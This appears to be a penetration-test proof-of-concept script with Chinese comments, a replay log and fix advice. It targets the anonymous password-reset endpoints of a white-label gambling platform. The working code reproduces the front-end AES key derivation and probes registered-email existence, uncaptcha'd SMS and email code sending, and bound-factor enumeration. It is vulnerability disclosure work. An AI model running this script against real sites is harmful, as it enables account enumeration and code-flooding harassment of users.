#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WG-lobby 系白标盘（/hall/api）未登录发码面核查 —— 找回密码链路

覆盖端点：
  POST /hall/api/member/user/email/creatEmail          邮箱发码：响应 data.isExist 直读账号是否存在
  POST /hall/api/member/shortMsg/create                短信发码：无图形码/滑块前置
  POST /hall/api/member/user/notLogin/resetPassVerify  绑定因子差分 1202 / 1203 / 1253
  （resetPasswd 的 4020/2006 存在性 oracle 见 kb id 1146；resetPassVerify 的 12xx oracle 见 kb id 648）

用法：
  python3 poc.py https://<TENANT_HOST> <siteCode> <currency>
  例: python3 poc.py https://<cloudfront-or-api-domain> 1863 USDT

环境：python3 + requests + pycryptodome
注意：
  * 本机有系统代理时必须让代理失效（本脚本 trust_env=False；curl 用 --noproxy '*'），
    否则代理页会造出假 200 —— 本类目标最常见的误判来源。
  * staticToken 是匿名 getSysInfo 下发的平台级公开常量，不是用户凭据；每租户不同，现取现用。
  * 只做发码/存在性判定，不要据此宣称账号接管（见文末「未取证」）。
"""
import base64
import hashlib
import json
import sys
import time

import requests
from Crypto.Cipher import AES

requests.packages.urllib3.disable_warnings()

HOST = (sys.argv[1] if len(sys.argv) > 1 else "https://<TENANT_HOST>").rstrip("/")
SITE = sys.argv[2] if len(sys.argv) > 2 else "1863"
CURRENCY = sys.argv[3] if len(sys.argv) > 3 else "USDT"

IV = b"5421698523412578"          # 同系前端固定 IV
PATH_SYS = "/hall/api/gohal/getSysInfo"
PATH_EMAIL = "/hall/api/member/user/email/creatEmail"
PATH_SMS = "/hall/api/member/shortMsg/create"
PATH_VERIFY = "/hall/api/member/user/notLogin/resetPassVerify"

S = requests.Session()
S.trust_env = False               # 不走系统代理


def get_static_token():
    """匿名取平台级公开 staticToken（不是用户凭据）。"""
    r = S.get(HOST + PATH_SYS,
              params={"os_type": 4, "now": int(time.time())},
              headers={"siteCode": SITE, "currency": CURRENCY},
              verify=False, timeout=20)
    r.raise_for_status()
    data = r.json().get("data", {})
    # 顺带看租户开关：enable_using_gmail=2 时邮箱通道通常关闭（creatEmail 回 1044）
    print(f"[*] enable_using_gmail={data.get('enable_using_gmail')} "
          f"loginRegister={data.get('loginRegister')}")
    return data.get("token", "")


def derive_key(token):
    """k1 = md5(staticToken + md5hex(staticToken))[2:18] -> 16B ASCII"""
    h = hashlib.md5(token.encode()).hexdigest()
    return hashlib.md5((token + h).encode()).hexdigest()[2:18].encode()


def enc(plain: str, key: bytes) -> str:
    """AES-128-CBC + ZeroPadding(补 0x00，不是 PKCS7) + base64。
    注意：同族 resetPasswd 用 PKCS7，padding 填错会直接回 2006。"""
    raw = plain.encode()
    raw += b"\x00" * (16 - len(raw) % 16)
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(raw)).decode()


def headers(token, mode="chipher", ctype="text/plain", version=False):
    h = {
        "siteCode": SITE,
        "currency": CURRENCY,
        "token": token,
        "x-data-mode": mode,      # 产品里就是这个拼写
        "Content-Type": ctype,
    }
    if version:
        h["x-version"] = "9"      # 遇到边缘 403 + 13B "403 forbidden" 时加
    return h


def post(path, body, token, key, **hkw):
    r = S.post(HOST + path,
               data=enc(json.dumps(body, separators=(",", ":")), key),
               headers=headers(token, **hkw), verify=False, timeout=20)
    try:
        return r.status_code, r.json(), r.text.strip()
    except Exception:
        return r.status_code, {"_raw": r.text.strip()[:200]}, r.text.strip()[:200]


def main():
    token = get_static_token()
    if not token:
        print("[!] getSysInfo 未返回 data.token：检查 siteCode/currency 或请求是否被代理污染")
        return
    key = derive_key(token)
    print(f"[*] siteCode={SITE} currency={CURRENCY} staticToken={token}")
    print(f"[*] k1={key.decode()}")

    # ---- 1) 邮箱发码：响应直接回 isExist ----
    sc, j, raw = post(PATH_EMAIL,
                      {"email": "nobody@example.com",
                       "create_mode": 3,
                       "scene": "forget_password"}, token, key)
    is_exist = (j.get("data") or {}).get("isExist")
    print(f"[email] HTTP {sc} code={j.get('code')} isExist={is_exist} | {raw[:200]}")
    if j.get("code") == 1 and isinstance(is_exist, bool):
        print("    -> 成立：服务端显式回显邮箱是否已注册（true=已注册 / false=未注册）")
    elif j.get("code") == 1044:
        print("    -> 该租户邮箱发码未开启（enable_using_gmail=2），改走短信通道")

    # ---- 2) 同一邮箱重发：软频控证明可滥用轰炸 ----
    time.sleep(3.2)
    sc, j, raw = post(PATH_EMAIL,
                      {"email": "nobody@example.com",
                       "create_mode": 3,
                       "scene": "forget_password"}, token, key)
    print(f"[email-retry] HTTP {sc} code={j.get('code')} | {raw[:160]}")
    if j.get("code") == 35001:
        print("    -> 仅 60s 级软频控（410335001 发送频率过快），换邮箱即可继续")

    # ---- 3) 短信发码：无图形码前置 ----
    time.sleep(1)
    sc, j, raw = post(PATH_SMS, {}, token, key)
    print(f"[sms-empty] HTTP {sc} code={j.get('code')} | {raw[:160]}")
    time.sleep(1)
    sc, j, raw = post(PATH_SMS, {"phone_number": "+12025550100"}, token, key)
    print(f"[sms] HTTP {sc} code={j.get('code')} | {raw[:160]}")
    if j.get("code") == 1120:
        print("    -> 请求已进业务层且无 captcha/滑块前置（仅号码有效性校验）")

    # ---- 4) 绑定因子差分（与 kb 648 重叠，仅作回归）----
    # 用自己注册的账号做阳性基线，否则随机账号会因不存在而分支不同
    user = "<SELF_MINTED_USER>"
    for t, name in ((2, "EMAIL"), (3, "PHONE")):
        time.sleep(1.5)
        body = {"username": user, "password": "<REDACTED>",
                "firstVerify": {"type": t}}
        sc, j, raw = post(PATH_VERIFY, body, token, key)
        print(f"[verify type={t} {name}] HTTP {sc} code={j.get('code')} | {raw[:160]}")
    time.sleep(1.5)
    sc, j, raw = post(PATH_VERIFY, {"username": user, "password": "<REDACTED>"},
                      token, key)
    print(f"[verify no-firstVerify] HTTP {sc} code={j.get('code')} | {raw[:160]}")


if __name__ == "__main__":
    main()

# ============================================================================
# 实测回放（2026-11-10，siteCode 1863 / USDT，入口 ELB:12478 同族租户）
# ----------------------------------------------------------------------------
# ① 匿名 POST /hall/api/member/user/email/creatEmail
#    头: siteCode:1863  currency:USDT  token:<STATIC_TOKEN_FROM_GETSYSINFO>
#        x-data-mode:chipher  Content-Type:text/plain
#    体(base64 AES-128-CBC zeroPad, json 无空格):
#      {"email":"nobody@example.com","create_mode":3,"scene":"forget_password"}
#    -> 200 / 172B {"code":1,"msg":"返回成功",
#                   "data":{"msg":"","isExist":false,"quickVerify":false}}
#    3.2s 后同体重发
#    -> 200 / 123B {"errorCode":410335001,"code":35001,"msg":"发送频率过快"}
#
# ② 匿名 POST /hall/api/member/shortMsg/create
#    体 {}                    -> {"code":2006,"msg":"phone_number is a required field"}
#    体 {"phone_number":"1"} / {"phone_number":"+12025550100"}
#      -> 三租户 1863 / 1185 / 2122 统一 {"code":1120,"msg":"无效的手机号"}
#    全程无 captcha / 滑块前置
#
# ③ 租户通道差异：1185(d3jwoykbo19lj6) / 2122(d3ad86eyq9pzaw) 的 email/creatEmail
#    -> {"code":1044,"msg":"邮箱发送未开启"}
#    （与 getSysInfo 的 enable_using_gmail=2 一致；发码通道按租户开关）
#
# ④ 未登录 POST /hall/api/member/user/notLogin/resetPassVerify（siteCode 1863，自建账号）
#    {username,password,firstVerify:{type:2,email_code:"000000"}} -> {"code":1202,"msg":"未绑定邮箱"}
#    {username,password,firstVerify:{type:3}}                    -> {"code":1203,"msg":"未绑定手机"}
#    {username,password}（无 firstVerify）                        -> {"code":1253,"msg":"请选择正确的验证方式"}
#    不存在账号 POST resetPasswd                                  -> {"code":2006}（详见 kb 1146）
#
# 产物：s1_sendcode.json / s2_mint.json / s3_register.json / s4_1863_factor.json
# ============================================================================
#
# 未取证（不要越界宣称）：
#   * isExist=true（已注册邮箱）分支：缺自有收件载体，未验证是否存在可区分回显；
#   * OTP 位数/时效/可爆破性：同样缺收件载体；
#   * 因此本条目只证明「匿名发码无 captcha + 存在性直读 + 可滥用轰炸」，不包含账号接管。
#
# 修复建议（供参考）：
#   1) 发码前强制图形验证码/行为风控，且与登录态无关的匿名调用要限流到手机号/邮箱维度+IP 维度；
#   2) 响应中删除 isExist/quickVerify 这类账号属性字段，统一回「验证码已发送」；
#   3) 找回链路所有步骤统一错误码，避免 1202/1203/1253/2006 形成因子差分；
#   4) 租户级 enable_using_gmail 关闭时不仅回 1044，也要在网关层禁止该路由被匿名探测。